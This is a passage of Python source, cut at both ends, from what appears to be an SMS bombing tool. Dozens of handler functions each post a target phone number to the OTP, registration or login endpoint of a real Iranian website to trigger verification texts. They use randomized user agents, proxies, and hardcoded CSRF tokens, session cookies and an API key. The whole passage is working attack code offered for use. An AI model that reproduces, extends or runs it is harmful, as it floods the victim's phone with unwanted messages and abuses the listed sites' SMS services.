"https://m.wisgoon.com/","accept-encoding": "gzip, deflate, br","accept-language": "en-GB,en-US;q\u003d0.9,en;q\u003d0.8,fa;q\u003d0.7", }, timeout=5)

@handler.sms_api
def snappdoctor(num, proxies):
    rhead = {"user-agent": generate_user_agent()}
    get(f'https://core.snapp.doctor/Api/Common/v1/sendVerificationCode/{num}/sms?cCode=+98', headers=rhead, timeout=5)

@handler.sms_api
def tagmond(num, proxies):

    rhead = {"user-agent": generate_user_agent()}
    post('https://tagmond.com/phone_number', data='utf8=%E2%9C%93&phone_number=' +"0"+num+'&g-recaptcha-response=', headers=rhead)

@handler.sms_api
def doctoreto(num, proxies):
    post('https://api.doctoreto.com/api/web/patient/v1/accounts/register', 

    json={"mobile": "0"+num, "country_id": 205}, 

    headers={'Connection': 'keep-alive','Accept': 'application/json','X-Requested-With': 'XMLHttpRequest','User-Agent': generate_user_agent(os="win"),'Content-Type': 'application/json;charset=UTF-8','Origin': 'https://doctoreto.com','Sec-Fetch-Site': 'same-origin','Sec-Fetch-Mode': 'cors','Sec-Fetch-Dest': 'empty','Referer': 'https://doctoreto.com/','Accept-Language': 'en-US,en;q=0.9'})

@handler.sms_api
def olgoo(num, proxies):
    olD = {'contactInfo[mobile]': '0'+num,'contactInfo[agreementAccepted]': '1','contactInfo[teachingFieldId]': '1','contactInfo[eduGradeIds][7]': '7','submit_register': '1'}
    olU = 'https://www.olgoobooks.ir/sn/userRegistration/?&requestedByAjax=1&elementsId=userRegisterationBox'
    olH = {'Accept': 'text/plain, */*; q=0.01','Accept-Encoding': 'gzip, deflate, br','Accept-Language': 'en-US,en;q=0.9','Connection': 'keep-alive','Content-Length': '163','Content-Type': 'application/x-www-form-urlencoded','Cookie': 'PHPSESSID=l1gv6gp0osvdqt4822vaianlm5','Host': 'www.olgoobooks.ir','Origin': 'https://www.olgoobooks.ir','Referer': 'https://www.olgoobooks.ir/sn/userRegistration/','X-Requested-With': 'XMLHttpRequest','user-agent': generate_user_agent(os="linux")}
    post(proxies=proxies, url=olU, headers=olH, data=olD).text


@handler.sms_api
def pakhsh(num, proxies):
    paD = f'action=digits_check_mob&countrycode=%2B98&mobileNo=0{num}&csrf=fdaa7fc8e6&login=2&username=&email=&captcha=&captcha_ses=&json=1&whatsapp=0'
    paU = 'https://www.pakhsh.shop/wp-admin/admin-ajax.php'
    paH = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '143','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','cookie': 'digits_countrycode=98; _wpfuuid=b21e7550-db54-469f-846d-6993cfc4815d','origin': 'https://www.pakhsh.shop','referer': 'https://www.pakhsh.shop/%D9%85%D8%B1%D8%A7%D8%AD%D9%84-%D8%AB%D8%A8%D8%AA-%D8%B3%D9%81%D8%A7%D8%B1%D8%B4-%D9%88-%D8%AE%D8%B1%DB%8C%D8%AF/','user-agent': generate_user_agent(os="linux"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url=paU, headers=paH, data=paD)


@handler.sms_api
def didnegar(num, proxies):
    paD = f'action=digits_check_mob&countrycode=%2B98&mobileNo={num}&csrf=4c9ac22ff4&login=1&username=&email=&captcha=&captcha_ses=&digits=1&json=1&whatsapp=0&mobmail=0{num}&dig_otp=&digits_login_remember_me=1&dig_nounce=4c9ac22ff4'
    paU = 'https://www.didnegar.com/wp-admin/admin-ajax.php'
    paH = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '143','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','cookie': 'PHPSESSID=881f0d244b83c1db49d4c39e5fe7b108; digits_countrycode=98; _5f9d3331dba5a62b1268c532=true','origin': 'https://www.didnegar.com','referer': 'https://www.didnegar.com/my-account/?login=true&back=home&page=1','user-agent': generate_user_agent(os="linux"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url=paU, headers=paH, data=paD)

@handler.sms_api
def see5(num, proxies):
    seD = {'mobile': '0'+num,'action': 'sendsms'}
    seU = 'https://crm.see5.net/api_ajax/sendotp.php'
    seH = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '33','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','cookie': '_ga=GA1.2.1824452401.1639326535; _gid=GA1.2.438992536.1639326535; analytics_campaign={%22source%22:%22google%22%2C%22medium%22:%22cpc%22%2C%22campaign%22:%22adwords%22%2C%22content%22:%22adwords%22}; crisp-client%2Fsession%2Fc55c0d24-98fe-419a-862f-0b31e955fd59=session_812ec81d-13c1-4a69-a494-ad54e1f290ef; __utma=55084201.1824452401.1639326535.1639326540.1639326540.1; __utmc=55084201; __utmz=55084201.1639326540.1.1.utmcsr=Ads|utmgclid=EAIaIQobChMIsfOridfe9AIV5o5oCR2zJQjCEAMYAiAAEgLT8fD_BwE|utmccn=Exact-shopsaz|utmcmd=cpc|utmctr=(not%20provided); _gac_UA-62787234-1=1.1639326540.EAIaIQobChMIsfOridfe9AIV5o5oCR2zJQjCEAMYAiAAEgLT8fD_BwE; __utmt=1; __utmb=55084201.3.10.1639326540; WHMCSkYBsAa1NDZ2k=6ba6de855ce426e25ea6bf402d1dc09c','origin': 'https://crm.see5.net','referer': 'https://crm.see5.net/clientarea.php','user-agent': generate_user_agent(os="linux"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url=seU, headers=seH, data=seD)

@handler.sms_api
def ghabzino(num, proxies):
    ghJ = {"Parameters": {"ApplicationType": "Web","ApplicationUniqueToken": None,"ApplicationVersion": "1.0.0","MobileNumber": '0'+num}}
    ghU = 'https://application2.billingsystem.ayantech.ir/WebServices/Core.svc/requestActivationCode'
    ghH = {'accept': 'application/json, text/plain, */*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-type': 'application/json','origin': 'https://ghabzino.com','referer': 'https://ghabzino.com/','user-agent': generate_user_agent(os="linux")}
    get(proxies=proxies, url=ghU, headers=ghH, json=ghJ)

@handler.sms_api
def simkhan(num, proxies):
    ghJ = {"mobileNumber": '0'+num,"ReSendSMS": False}
    ghU = 'https://www.simkhanapi.ir/api/users/registerV2'
    ghH = {'Accept': 'application/json','Accept-Encoding': 'gzip, deflate, br','Accept-Language': 'en-US,en;q=0.9','Authorization': 'Bearer undefined','Connection': 'keep-alive','Content-Type': 'application/json','Host': 'www.simkhanapi.ir','Origin': 'https://simkhan.ir','Referer': 'https://simkhan.ir/','User-Agent': generate_user_agent(os="linux")}
    post(proxies=proxies, url=ghU, headers=ghH, json=ghJ)

@handler.sms_api
def drsaina(num, proxies):
    ghD = f"__RequestVerificationToken=CfDJ8NPBKm5eTodHlBQhmwjQAVUgCtuEzkxhMWwcm9NyjTpueNnMgHEElSj7_JXmfrsstx9eCNrsZ5wiuLox0OSfoEvDvJtGb7NC5z6Hz7vMEL4sBlF37_OryYWJ0CCm4gpjmJN4BxSjZ24pukCJF2AQiWg&noLayout=False&action=checkIfUserExistOrNot&lId=&codeGuid=00000000-0000-0000-0000-000000000000&PhoneNumber={'0'+num}&confirmCode=&fullName=&Password=&Password2="
    ghU = 'https://www.drsaina.com/RegisterLogin?ReturnUrl=%2Fconsultation'
    ghH = {'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','cache-control': 'max-age=0','content-type': 'application/x-www-form-urlencoded','cookie': '.AspNetCore.Antiforgery.ej9TcqgZHeY=CfDJ8NPBKm5eTodHlBQhmwjQAVWqg8-UO73YXzMYVhYk28IlZQexrnyEhYldxs2Ylnp3EZE2o3tccNQ0E7vRSUGVMNDfmcFOKPcUCG7sysT7unE5wui_vwzMvyCNDqIRZ1Wxd2AKD3s3lu-2BvFOXc_j7ts; anonymousId=-fmvaw07O1miRXbHtKTVT; segmentino-user={"id":"-fmvaw07O1miRXbHtKTVT","userType":"anonymous"}; _613757e830b8233caf20b7d3=true; _ga=GA1.2.1051525883.1639482327; _gid=GA1.2.2109855712.1639482327; __asc=bf42042917db8c3006a2b4dcf49; __auc=bf42042917db8c3006a2b4dcf49; analytics_token=a93f2bb1-30d0-4e99-18cc-b84fcda27ae9; yektanet_session_last_activity=12/14/2021; _yngt_iframe=1; _gat_UA-126198313-1=1; analytics_campaign={%22source%22:%22google%22%2C%22medium%22:%22cpc%22%2C%22campaign%22:%22adwords%22%2C%22content%22:%22adwords%22}; analytics_session_token=efcee442-344d-1374-71b8-60ca960029c9; _yngt=d628b56e-eef52-280a4-4afe0-012e33e23ce9b; _gac_UA-126198313-1=1.1639482345.EAIaIQobChMImrmRrJvj9AIV2ZTVCh07_gUpEAAYASAAEgILoPD_BwE; cache_events=true','origin': 'https://www.drsaina.com','referer': 'https://www.drsaina.com/RegisterLogin?ReturnUrl=%2Fconsultation','upgrade-insecure-requests': '1','user-agent': generate_user_agent(os="linux")}
    post(proxies=proxies, url=ghU, headers=ghH, data=ghD).text

@handler.sms_api
def limome(num, proxies):
    liD = {'mobileNumber': num,'country': '1'}
    liU = 'https://my.limoome.com/api/auth/login/otp'
    liH = {'Accept': 'application/json, text/javascript, */*; q=0.01','Accept-Encoding': 'gzip, deflate, br','Accept-Language': 'en-US,en;q=0.9','Connection': 'keep-alive','Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8','Cookie': 'sess=00da3860-929a-4429-aef9-82bb64f9a439; basalam-modal=1','Host': 'my.limoome.com','Origin': 'https://my.limoome.com','Referer': 'https://my.limoome.com/login?redirectlogin=%252Fdiet%252Fpayment','User-Agent': generate_user_agent(os="linux"),'X-Requested-With': 'XMLHttpRequest'}
    post(proxies=proxies, url=liU, headers=liH, data=liD)

@handler.sms_api
def devsloop(num, proxies):
    n4 = f"number=0{num}&state=number&"
    headers = {"Content-Type": "application/x-www-form-urlencoded; charset\u003dUTF-8","User-Agent": generate_user_agent(os="android"), "Host": "i.devslop.app", "Connection": "Keep-Alive", "Accept-Encoding": "gzip", "Content-Length": "32"}
    post(proxies=proxies, url="https://i.devslop.app/app/ifollow/api/otp.php", headers=headers, data=n4)

@handler.sms_api
def hiword(num, proxies):
    rhead = {"user-agent": generate_user_agent()}
    n4 = {"identifier": "0"+num}
    post(proxies=proxies, url="https://hiword.ir/wp-json/otp-login/v1/login", data=n4, headers=rhead)

@handler.sms_api
def behzadshami(num, proxies): 
    n4 = f"action=digits_check_mob&countrycode=%2B98&mobileNo={num}&csrf=3b4194a8bb&login=2&username=&email=&captcha=&captcha_ses=&digits=1&json=1&whatsapp=0&digits_reg_%D9%81%DB%8C%D9%84%D8%AF%D9%85%D8%AA%D9%86%DB%8C1642498931181=Nvgu&digregcode=%2B98&digits_reg_mail={num}&dig_otp=&code=&dig_reg_mail=&dig_nounce=3b4194a8bb"
    rhead = {'content-length': '142', 'sec-ch-ua': '"Chromium";v="110", "Not A(Brand";v="24", "Google Chrome";v="110"', 'accept': '*/*', 'content-type': 'application/x-www-form-urlencoded; charset=UTF-8', 'x-requested-with': 'XMLHttpRequest', 'sec-ch-ua-mobile': '?1', 'user-agent': generate_user_agent(os="android"), 'sec-ch-ua-platform': '"Android"', 'origin': 'https://behzadshami.com', 'sec-fetch-site': 'same-origin', 'sec-fetch-mode': 'cors', 'sec-fetch-dest': 'empty', 'referer': 'https://behzadshami.com/my-account/', 'accept-encoding': 'gzip, deflate, br', 'accept-language': 'fa-IR,fa;q=0.9,en-US;q=0.8,en;q=0.7', 'cookie': 'digits_countrycode=98'}
    post(proxies=proxies, url="https://behzadshami.com/wp-admin/admin-ajax.php",data=n4, headers=rhead)

@handler.sms_api
def ghasedak24(num, proxies):
    rhead = {"user-agent": generate_user_agent()}
    n4 = {"username": "0"+num}
    post(proxies=proxies, url="https://ghasedak24.com/user/ajax_register", data=n4, headers=rhead)

@handler.sms_api
def iranketab(num, proxies):
        rhead = {"user-agent": generate_user_agent()}
        n4 = {"UserName": "0"+num}
        post(proxies=proxies, url="https://www.iranketab.ir/account/register", data=n4, headers=rhead)

@handler.sms_api
def ketabchi(num, proxies):
    rhead = {"user-agent": generate_user_agent()}
    n4 = {"phoneNumber": "0"+num}
    post(proxies=proxies, url="https://ketabchi.com/api/v1/auth/requestVerificationCode", data=n4, headers=rhead)

@handler.sms_api
def takfarsh(num, proxies):
    n4 = {"phone_email": "0"+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://takfarsh.com/wp-content/themes/bakala/template-parts/send.php", data=n4, headers=rhead)
            
@handler.sms_api
def dadpardaz(num, proxies):
    n4 = {"mobile": "0"+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://dadpardaz.com/advice/getLoginConfirmationCode", data=n4, headers=rhead)
            
@handler.sms_api
def iranicard(num, proxies):
    n4 = {"mobile": "0"+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://api.iranicard.ir/api/v1/register", data=n4, headers=rhead)
            
@handler.sms_api
def pubgsell(num, proxies):
        rhead = {"user-agent": generate_user_agent()}
        post(proxies=proxies, url=f"https://pubg-sell.ir/loginuser?username=0{num}", headers=rhead)
            
@handler.sms_api
def tj8(num, proxies):
    n4 = {"mobile": "0"+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://tj8.ir/auth/register", data=n4, headers=rhead)

@handler.sms_api
def mashinbank(num, proxies):
    n4 = {"mobileNumber": "0"+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://mashinbank.com/api2/users/check", data=n4, headers=rhead)
            
@handler.sms_api
def cinematicket(num, proxies):
    n4 = {"phone_number": "0"+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://cinematicket.org/api/v1/users/signup", data=n4, headers=rhead)
            
@handler.sms_api
def kafegheymat(num, proxies):
    n4 = {"phone": "0"+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://kafegheymat.com/shop/getLoginSms", data=n4, headers=rhead)

@handler.sms_api
def snappexpress(num, proxies):
    n4 = {"cellphone": "0"+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://api.snapp.express/mobile/v4/user/loginMobileWithNoPass?client=PWA&optionalClient=PWA&deviceType=PWA&appVersion=5.6.6&optionalVersion=5.6.6&UDID=bb65d956-f88b-4fec-9911-5f94391edf85", data=n4, headers=rhead)

@handler.sms_api
def opco(num, proxies):
    n4 = {"telephone": "0"+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://shop.opco.co.ir/index.php?route=extension/module/login_verify/update_register_code", data=n4, headers=rhead)


@handler.sms_api
def melix(num, proxies):
    n4 = {"mobile": "0"+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://melix.shop/site/api/v1/user/otp", json=n4, headers=rhead)
            
@handler.sms_api
def safiran(num, proxies):
    n4 = {"mobile": "0"+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://safiran.shop/login", json=n4, headers=rhead)
    

@handler.sms_api
def pirankalaco(num, proxies):
    head = {'accept': '*/*','Accept-Encoding': 'gzip, deflate, br','Accept-Language': 'en-US,en;q=0.9','Content-Length': '17','Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8','Origin': 'https://pirankalaco.ir','Referer': 'https://pirankalaco.ir/shop/login.php','Sec-Ch-Ua': '".Not/A)Brand";v="99", "Google Chrome";v="103", "Chromium";v="103"','Sec-Ch-Ua-mobile': '?0','Sec-Ch-Ua-platform': 'Windows','Sec-Fetch-Dest': 'empty','User-Agent': generate_user_agent(os="win"),'X-Requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://pirankalaco.ir/shop/SendPhone.php",data=f"phone=0{num}",headers=head)
            
@handler.sms_api
def tnovin(num, proxies):
    head = {'accept': '*/*','Accept-Encoding': 'gzip, deflate, br','Accept-Language': 'en-US,en;q=0.9','Content-Length': '17','Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8','Host': 'shop.tnovin.com','Origin': 'http://shop.tnovin.com','Referer': 'http://shop.tnovin.com/login','Sec-Ch-Ua': '".Not/A)Brand";v="99", "Google Chrome";v="103", "Chromium";v="103"','Sec-Ch-Ua-mobile': '?0','Sec-Ch-Ua-platform': 'Windows','Sec-Fetch-Dest': 'empty','User-Agent': generate_user_agent(os="win"),'X-Requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="http://shop.tnovin.com/login",data=f"phone=0{num}",headers=head)
            
@handler.sms_api
def dastakht(num, proxies):
    n4 = {"mobile": num,"countryCode":98,"device_os":2}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://dastkhat-isad.ir/api/v1/user/store",json=n4, headers=rhead)
            
@handler.sms_api
def hamlex(num, proxies):
    n4 =  f"fullname=%D9%85%D9%85%D8%AF&phoneNumber=0{num}&register="
    h4 = {'Accept': '*/*','Accept-Encoding': 'gzip, deflate, br','Accept-Language': 'en-US,en;q=0.9','Content-Length': '61','Content-Type': 'application/x-www-form-urlencoded','Origin': 'https://hamlex.ir','Referer': 'https://hamlex.ir/register.php','Sec-Ch-Ua': '"Chromium";v="104", " Not A;Brand";v="99", "Google Chrome";v="104"','Sec-Ch-Ua-Mobile': '?0','Sec-Ch-Ua-Platform': 'Windows','sec-fetch-dest': 'document','sec-fetch-mode': 'navigate','sec-fetch-site': 'same-origin','sec-fetch-user': '?1','upgrade-insecure-requests': '1','User-Agent': generate_user_agent(os="win")}
    post(proxies=proxies, url="https://hamlex.ir/register.php",data=n4,headers=h4)
            
@handler.sms_api
def irwco(num, proxies):
    n4 =  f"mobile=0{num}"
    h4 = {'Accept': '*/*','Accept-Encoding': 'gzip, deflate, br','Accept-Language': 'en-US,en;q=0.9','Content-Length': '18','Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8','Origin': 'https://irwco.ir','Referer': 'https://irwco.ir/register','Sec-Ch-Ua': '"Chromium";v="104", " Not A;Brand";v="99", "Google Chrome";v="104"','Sec-Ch-Ua-Mobile': '?0','Sec-Ch-Ua-Platform': 'Windows','Sec-Fetch-Dest': 'empty','Sec-Fetch-Mode': 'cors','Sec-Fetch-Site': 'same-origin','User-Agent': generate_user_agent(os="win"),'X-Requested-Rith': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://irwco.ir/register",data=n4,headers=h4)


@handler.sms_api
def moshaveran724(num, proxies):
    n4 =  f"againkey=0{num}&cache=false"
    h4 = {'Accept': '*/*','Accept-Encoding': 'gzip, deflate, br','Accept-Language': 'en-US,en;q=0.9','Content-Length': '32','Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8','Origin': 'https://moshaveran724.ir','Referer': 'https://moshaveran724.ir/user/register/','Sec-Ch-Ua': '"Chromium";v="104", " Not A;Brand";v="99", "Google Chrome";v="104"','Sec-Ch-Ua-Mobile': '?0','Sec-Ch-Ua-Platform': 'Windows','Sec-Fetch-Dest': 'empty','Sec-Fetch-Mode': 'cors','Sec-Fetch-Site': 'same-origin','User-Agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://moshaveran724.ir/m/pms.php",data=n4,headers=h4)

@handler.sms_api
def sibbank(num, proxies):
    n4 = {"phone_number": "0" + num}
    h4 = {'accept': 'application/json, text/plain, */*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.5','connection': 'keep-alive','content-length': '30','content-type': 'application/json','host': 'api.sibbank.ir','origin': 'https://sibbank.ir','referer': 'https://sibbank.ir/','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-site','TE': 'trailers','user-agent': generate_user_agent(os="mac")}
    post(proxies=proxies, url="https://api.sibbank.ir/v1/auth/login",json=n4,headers=h4)
                        

@handler.sms_api
def steelalborz(num, proxies):
    n4 = f'action=digits_check_mob&countrycode=%2B98&mobileNo=0{num}&csrf=2aae5b41f1&login=2&username=&email=&captcha=&captcha_ses=&digits=1&json=1&whatsapp=0&digregcode=%2B98&digits_reg_mail=0{num}&dig_otp=&code=&dig_reg_mail=&dig_nounce=2aae5b41f1'
    h4 = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '248','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','origin': 'https://steelalborz.com','referer': 'https://steelalborz.com/?login=true&page=1&redirect_to=https%3A%2F%2Fsteelalborz.com%2F','sec-ch-ua': '"Chromium";v="104", " Not A;Brand";v="99", "Google Chrome";v="104"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://steelalborz.com/wp-admin/admin-ajax.php",data=n4,headers=h4)
    
@handler.sms_api
def arshian(num, proxies):
    n4 = {"country_code":"98","phone_number": num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://api.arshiyan.com/send_code",json=n4, headers=rhead)


@handler.sms_api
def topnoor(num, proxies):
    n4 = {"mobile":"0"+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://backend.topnoor.ir/web/v1/user/otp",json=n4, headers=rhead)

@handler.sms_api
def alinance(num, proxies):
    n4 =  {"phone_number":"0"+num}
    
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://api.alinance.com/user/register/mobile/send/",json=n4, headers=rhead)
            

@handler.sms_api
def alopeyk(num, proxies):
    n4 = {"type":"CUSTOMER","model":"Chrome 104.0.0.0","platform":"pwa","version":"10","manufacturer":"Windows","isVirtual":False,"serial":True,"app_version":"1.2.6","uuid":True,"phone":"0"+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://api.alopeyk.com/api/v2/login?platform=pwa",json=n4, headers=rhead)

@handler.sms_api
def alopeyksafir(num, proxies):
    n4 = {'phone':'0'+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://api.alopeyk.com/safir-service/api/v1/login",json=n4, headers=rhead)
               
@handler.sms_api
def chaymarket(num, proxies):
    n4 = f"action=digits_check_mob&countrycode=%2B98&mobileNo=0{num}&csrf=c832b38a97&login=2&username=&email=&captcha=&captcha_ses=&json=1&whatsapp=0"
    rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '143','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','origin': 'https://www.chaymarket.com','referer': 'https://www.chaymarket.com/user/my-account/','sec-ch-ua': '"Chromium";v="104", " Not A;Brand";v="99", "Google Chrome";v="104"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://www.chaymarket.com/wp-admin/admin-ajax.php",data=n4, headers=rhead)
            
@handler.sms_api
def coffefastfoodluxury(num, proxies):
    n4 = f"action=digits_check_mob&countrycode=%2B98&mobileNo=0{num}&csrf=e23c15918c&login=2&username=&email=&captcha=&captcha_ses=&digits=1&json=1&whatsapp=0&digregcode=%2B98&digits_reg_mail=0{num}&dig_otp=&code=&dig_reg_mail=&dig_nounce=e23c15918c"

    rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '248','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','origin': 'https://coffefastfoodluxury.ir','referer': 'https://coffefastfoodluxury.ir/product-category/coffeshop/?login=true&page=1&redirect_to=https%3A%2F%2Fcoffefastfoodluxury.ir%2Fproduct-category%2Fcoffeshop%2F','sec-ch-ua': '"Chromium";v="104", " Not A;Brand";v="99", "Google Chrome";v="104"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'}
    post(proxies=proxies, url="https://coffefastfoodluxury.ir/wp-admin/admin-ajax.php",data=n4, headers=rhead)


@handler.sms_api
def dosma(num, proxies):
    n4 = {"username":"0"+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://app.dosma.ir/sendverify/",json=n4, headers=rhead)


@handler.sms_api
def ehteraman(num, proxies):
    n4 = {"mobile":"0"+num}
    rhead = {"user-agent": generate_user_agent()}
    post(proxies=proxies, url="https://api.ehteraman.com/api/request/otp",json=n4, headers=rhead)

@handler.sms_api
def mcishop(num, proxies):
    n4 = {"msisdn":num}
    rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','clientid': '1006ee1c-790c-45fa-a86d-ac36846b8e87','content-length': '23','content-type': 'application/json','origin': 'https://shop.mci.ir','referer': 'https://shop.mci.ir/','sec-ch-ua': '"Chromium";v="104", " Not A;Brand";v="99", "Google Chrome";v="104"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-site','user-agent': generate_user_agent(os="win")}
    post(proxies=proxies, url="https://api-ebcom.mci.ir/services/auth/v1.0/otp",json=n4, headers=rhead)
            
@handler.sms_api
def hamrahbours(num, proxies):
    n4 = {"MobileNumber":"0"+num}
    rhead = {'accept': 'application/json','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','ApiKey': '66a03e8e-fbc5-4b10-bdde-24c52488eb8bd6479050b','authorization': 'Bearer undefined','connection': 'keep-alive','content-length': '30','content-type': 'application/json','host': 'api.hbbs.ir','origin': 'https://app.hbbs.ir','referer': 'https://app.hbbs.ir/','sec-ch-ua': '"Chromium";v="104", " Not A;Brand";v="99", "Google Chrome";v="104"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-site','user-agent': generate_user_agent(os="win")}
    post(proxies=proxies, url="https://api.hbbs.ir/authentication/SendCode",json=n4, headers=rhead)
            
@handler.sms_api
def homtick(num, proxies):
    n4 = {"mobileOrEmail":"0"+num,"deviceCode":"d520c7a8-421b-4563-b955-f5abc56b97ec","firstName":"","lastName":"","password":""}
    rhead = {'user-agent': generate_user_agent()}
    post(proxies=proxies, url="https://auth.homtick.com/api/V1/User/GetVerifyCode",json=n4, headers=rhead)
            
@handler.sms_api
def iranamlaak(num, proxies):
    n4 = {"AgencyMobile":"0"+num}
    rhead = {'user-agent': generate_user_agent()}
    post(proxies=proxies, url="https://api.iranamlaak.net/authenticate/send/otp/to/mobile/via/sms",json=n4, headers=rhead)
            
@handler.sms_api
def karchidari(num, proxies):
    n4 = {"mobile":"0"+num}
    rhead = {'user-agent': generate_user_agent()}
    post(proxies=proxies, url="https://api.kcd.app/api/v1/auth/login",json=n4, headers=rhead)
            
@handler.sms_api
def mazoo(num, proxies):
    n4 = {"phone":num}
    rhead = {'user-agent': generate_user_agent()}
    post(proxies=proxies, url="https://mazoocandle.ir/login",json=n4, headers=rhead)
            
@handler.sms_api
def paymishe(num, proxies):
    n4 = {"mobile":"0"+num}
    rhead = {'user-agent': generate_user_agent()}
    post(proxies=proxies, url="https://api.paymishe.com/api/v1/otp/registerOrLogin",json=n4, headers=rhead)
            
@handler.sms_api
def podro(num, proxies):
    n4 = {"mobile":"0"+num}
    rhead = {'user-agent': generate_user_agent()}
    post(proxies=proxies, url="https://api.paymishe.com/api/v1/otp/registerOrLogin",json=n4, headers=rhead)
            
@handler.sms_api
def rayshomar(num, proxies):
    n4 = f"MobileNumber=0{num}"
    rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','app-version': '2.0.6','content-length': '24','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','language': 'fa','origin': 'https://app.rayshomar.ir','os-type': 'webapp','referer': 'https://app.rayshomar.ir/','sec-ch-ua': '"Chromium";v="104", " Not A;Brand";v="99", "Google Chrome";v="104"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-site','user-agent': generate_user_agent(os="win")}
    post(proxies=proxies, url="https://api.rayshomar.ir/api/Register/RegistrMobile",data=n4, headers=rhead)

@handler.sms_api
def amoomilad(num, proxies):
    n4 = {"Token":"5c486f96df46520d1e4d4a998515b1de02392c9b903a7734ec2798ec55be6e5c","DeviceId":1,"PhoneNumber":"0"+num,"Helper":77942}
    rhead = {'user-agent': generate_user_agent()}
    post(proxies=proxies, url="https://amoomilad.demo-hoonammaharat.ir/api/v1.0/Account/Sendcode",json=n4, headers=rhead)

@handler.sms_api
def ashrafi(num, proxies):
    n4 = f"action=digits_check_mob&countrycode=%2B98&mobileNo={num}&csrf=54dfdabe34&login=1&username=&email=&captcha=&captcha_ses=&digits=1&json=1&whatsapp=0&mobmail={num}&dig_otp=&dig_nounce=54dfdabe34"
